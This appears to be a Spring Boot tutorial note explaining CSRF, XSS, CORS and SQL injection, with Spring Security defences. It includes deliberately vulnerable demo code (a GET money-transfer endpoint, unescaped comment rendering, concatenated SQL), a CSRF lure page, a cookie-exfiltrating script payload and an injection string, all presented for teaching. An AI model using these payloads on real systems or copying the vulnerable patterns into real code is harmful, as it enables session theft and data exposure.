# Spring Boot – Common Web Attacks: CSRF, XSS, CORS, SQL Injection (Spring Boot #32)

<!-- nav -->
⬅ [31 Spring Boot – JPA, Part 10: Specification API](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/31_JPA_Part10_Specification_API_Notes.md) · [Index](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/00_Spring_Boot_Index.md) · [33 Spring Boot – Security, Part 1: Setup and Architecture](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/33_Security_Part1_Setup_and_Architecture_Notes.md) ➡
<!-- nav -->

Sources: https://drive.google.com/file/d/1JINOQHR7j2B-R_9IaduT6wDn1MLpKfTX/view?usp=drive_link (typed notes), handwritten Security notes https://drive.google.com/file/d/141vCj7skqYhz12hdTGAyYns6Kw1CFCvG/view?usp=drive_link (covering Security Parts 1 to 9). The CSRF, session and CORS behaviour was checked on Spring Boot 3.5 with Spring Security 6.

Before starting Spring Security, let us understand some common attacks. Spring Security protects against most of them by default or with a small configuration.

## 1. CSRF (Cross-Site Request Forgery)

The user is **already authenticated** to a site. A CSRF attack **tricks the browser into making an unwanted request** to a site where the user is already authenticated. It is applicable **where state and session are managed** (the browser automatically attaches the session cookie to every request to that site).

In the demo, authentication is mandatory for all endpoints and it uses a session (stateful):

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {

        http.sessionManagement(session -> session.sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED))
            .authorizeHttpRequests(auth -> auth.anyRequest().authenticated())
            .formLogin(Customizer.withDefaults());

        return http.build();
    }
}
```

```java
@RestController
public class UserController {

    @GetMapping("/transfer")
    public String transferMoney(@RequestParam String amount, @RequestParam String to) {
        return "Transferred $" + amount + " to " + to;
    }

    @GetMapping("/")
    public String hello() {
        return "hello";
    }
}
```

**Step 1:** make the user authenticated on the server (log in). **Step 2:** send a malicious link to this authenticated user:

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CSRF Attack Demo</title>
</head>
<body>
    <h2>Click Below to Claim Your Reward!</h2>
    <a href="http://localhost:8080/transfer?amount=1000&to=attacker">
        <button>Claim My Money</button>
    </a>
</body>
</html>
```

As soon as the user clicks "Claim My Money", an **unwanted operation is executed:** the browser **appends the cookies (the session) too,** so the server thinks it is the user.

![CSRF](https://raw.githubusercontent.com/notnotnithin/Spring-Boot-Notes/main/Notes/diagrams/32_Attacks_Notes-01.png)

### Protection from CSRF

Use a **CSRF token:** it ensures that the request **originates from the legitimate source.** Authenticated forms or websites append the CSRF token in the request, and the server validates it against the token created at the time of the HTTP session creation. A forged request from another site cannot know the token.

(Spring Security enables CSRF protection **by default** for state changing requests, `POST`, `PUT`, `DELETE`. Verified: a `POST /logout` without the token was rejected with `403`, and the login form carries a hidden `_csrf` field. Note that a state changing action should never be a `GET`, as the video's `/transfer` demo is, which is why the attack works there.)

CSRF is **not a problem for stateless APIs** that use a token in the `Authorization` header (Basic over a stateless setup, JWT): the browser does not attach those automatically. That is why stateless configurations disable it (`csrf.disable()`), and why you should **not** disable it for form login.

## 2. XSS (Cross-Site Scripting)

It allows an attacker to **put a malicious script into a web page viewed by other users,** like a comments section page. Commonly used for **stealing the session** or defacing the website.

Demo: a `GET /xss` endpoint which loads all the comments (it is a `@Controller`, not a `@RestController`, so it looks for the `xss.html` template and renders it), and a `POST /comment` endpoint which **does not sanitise any user input** and simply stores the comment (say in a DB) and displays it during the GET call.

```java
@Controller
public class TestXSS {

    private final List<String> comments = new ArrayList<>();

    @GetMapping("/xss")
    public String showComments(Model model) {
        model.addAttribute("comments", comments);
        return "xss";                          // loads xss.html
    }

    @PostMapping("/comment")
    public String addComment(@RequestParam String comment) {
        comments.add(comment);
        return "redirect:/xss";
    }
}
```

`src/main/resources/templates/xss.html`:

```html
<!DOCTYPE html>
<html xmlns:th="http://www.w3.org/1999/xhtml">
<head>
    <title>XSS Demo</title>
</head>
<body>

<h2>Leave a Comment</h2>

<form action="/comment" method="post">
    <input type="text" name="comment" required>
    <button type="submit">Submit</button>
</form>

<h3>Comments:</h3>
<ul>
    <!-- Comments are directly injected without sanitization -->
    <li th:utext="${comment}" th:each="comment : ${comments}"></li>
</ul>

</body>
</html>
```

If an attacker submits `<script>alert("XSS Attack")</script>`, the script is stored and, when the comments are fetched and returned, **the browser executes it** for every viewer. Worse:

```html
<script>
    fetch('http://localhost:8080/steal?cookie=' + document.cookie);
</script>
```

Then any user who loads the comment page sends **their cookie to the attacker's URL.** That cookie holds the `JSESSIONID`, which the attacker can use to perform unwanted operations in the victim's active session.

### Protection from XSS

- **Proper escaping of user input** (converting special characters like `<` to `&lt;`). Template engines do this by default with `th:text`; the demo used `th:utext` (unescaped) on purpose.
- **Properly validating data before rendering.**
- Mark the session cookie **`HttpOnly`** so JavaScript cannot read it (Spring Boot's servlet container does this by default for `JSESSIONID`), and add a **Content-Security-Policy** header.

## 3. CORS (Cross-Origin Resource Sharing)

It is **not an attack** but a **security feature** that restricts web pages from making requests to a **different origin,** unless the server allows it.

**Origin = protocol + domain + port.**

![Origins](https://raw.githubusercontent.com/notnotnithin/Spring-Boot-Notes/main/Notes/diagrams/32_Attacks_Notes-02.png)

Examples:

| Client | Server | Same origin? |
|---|---|---|
| `https://localhost:8080` | `http://localhost:8080` | **No:** different protocol, so by default if the client tries to call the server, CORS blocks it |
| `https://localhost:9090` | `https://localhost:8080` | **No:** different port |
| `https://sub.localhost:9090` | `https://localhost:9090` | **No:** different domain (sub domain) |

Whenever there is a call between different origins, the **server has to allow it** by setting **`Access-Control-Allow-Origin`** and the other headers to allow the cross-origin request. (CORS is enforced by the **browser**; tools like Postman or `curl` ignore it, and it protects the user's browser, not the server.)

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {

        http.sessionManagement(session -> session.sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED))
            .authorizeHttpRequests(auth -> auth.anyRequest().authenticated())
            .cors(cors -> cors.configurationSource(request -> {
                CorsConfiguration config = new CorsConfiguration();
                config.setAllowedOrigins(List.of("https://sub.localhost:9090"));      // allow frontend
                config.setAllowedMethods(List.of("GET", "POST", "PUT", "DELETE"));
                config.setAllowedHeaders(List.of("Authorization", "Content-Type"));
                config.setAllowCredentials(true);
                return config;
            }))
            .formLogin(Customizer.withDefaults());

        return http.build();
    }
}
```

(Never combine `setAllowCredentials(true)` with an `*` allowed origin. For Spring MVC alone, `@CrossOrigin` on a controller or a `WebMvcConfigurer.addCorsMappings` does the same job.)

## 4. SQL injection

The attacker **manipulates the SQL query** by inserting malicious input into a user field.

```java
@GetMapping("/find")
public List<UserDetails> findUser(@RequestParam String name) {
    return userDetailsService.findByName(name);
}

// UNSAFE: user input is concatenated into the SQL
public List<UserDetails> findByName(String name) {

    String sql = "SELECT * FROM user_details WHERE user_name = '" + name + "'";

    return entityManager.createNativeQuery(sql, UserDetails.class)
                        .getResultList();
}
```

With `name = ' OR '1'='1` the query becomes `... WHERE user_name = '' OR '1'='1'` and returns **every** row (and worse inputs can drop tables or read other tables).

### Protection from SQL injection: parameterised queries

```java
public List<UserDetails> findByName(String name) {

    String sql = "SELECT * FROM user_details WHERE user_name = :name";

    return entityManager.createNativeQuery(sql, UserDetails.class)
                        .setParameter("name", name)
                        .getResultList();
}
```

The value is sent separately from the SQL text, so it can never change the structure of the query. Derived queries, JPQL with parameters and the Criteria API are safe in the same way (see [29 JPA Part 8](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/29_JPA_Part8_Derived_and_JPQL_Notes.md)); the danger is **string concatenation.**

## 5. Summary

| Attack | What it abuses | Protection |
|---|---|---|
| **CSRF** | the browser automatically sends the session cookie | CSRF token (default in Spring Security for stateful apps); stateless token auth |
| **XSS** | un-escaped user input rendered in a page | escape output, validate input, HttpOnly cookie, CSP |
| **CORS** | not an attack: browsers block cross-origin calls | server allows specific origins, methods and headers |
| **SQL injection** | string concatenation in SQL | parameterised queries |

To protect resources from these attacks we also need **authentication** (who are you) and **authorization** (what are you allowed to do): that is what Spring Security gives us, starting in [33 Setup and Architecture](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/33_Security_Part1_Setup_and_Architecture_Notes.md).

**In simple words:** CSRF makes your own browser act for you without your knowledge, XSS plants a script in a page other people trust, CORS is the browser's rule about who may talk to whom, and SQL injection sneaks SQL into a form field. Tokens, escaping, allow-lists and parameters are the cures.

---

<!-- nav -->
⬅ [31 Spring Boot – JPA, Part 10: Specification API](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/31_JPA_Part10_Specification_API_Notes.md) · [Index](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/00_Spring_Boot_Index.md) · [33 Spring Boot – Security, Part 1: Setup and Architecture](https://github.com/notnotnithin/Spring-Boot-Notes/blob/main/Notes/33_Security_Part1_Setup_and_Architecture_Notes.md) ➡
<!-- nav -->
